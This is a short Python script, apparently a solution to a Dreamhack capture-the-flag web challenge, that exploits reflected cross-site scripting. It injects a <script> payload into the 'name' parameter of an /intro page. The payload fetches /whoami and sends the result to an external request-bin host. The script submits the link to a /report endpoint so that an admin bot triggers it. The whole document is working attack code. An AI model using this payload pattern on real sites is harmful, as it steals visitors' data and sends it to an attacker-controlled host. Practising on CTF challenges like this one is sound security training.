from urllib.parse import quote, urlencode
from urllib.request import urlopen

TARGET = "http://localhost:8080"
BIN = "https://jpjgnby.request.dreamhack.games"

js = (
    'fetch("/whoami")'
    '.then(r => r.text())'
    f'.then(t => fetch("{BIN}/?d=" + encodeURIComponent(t)))'
)

payload = "<script>" + js + "</script>" 

path = "/intro?name=" + quote(payload) + "&detail=x"
print("[+] path:", path)

data = urlencode({"path": path}).encode()
res = urlopen(TARGET + "/report", data=data).read().decode()

print("[+] 결과:", "Success" if "Success" in res else "fail")
print("[+] 이제 Request Bin 페이지를 새로고침해서 DH{ 를 찾으세요")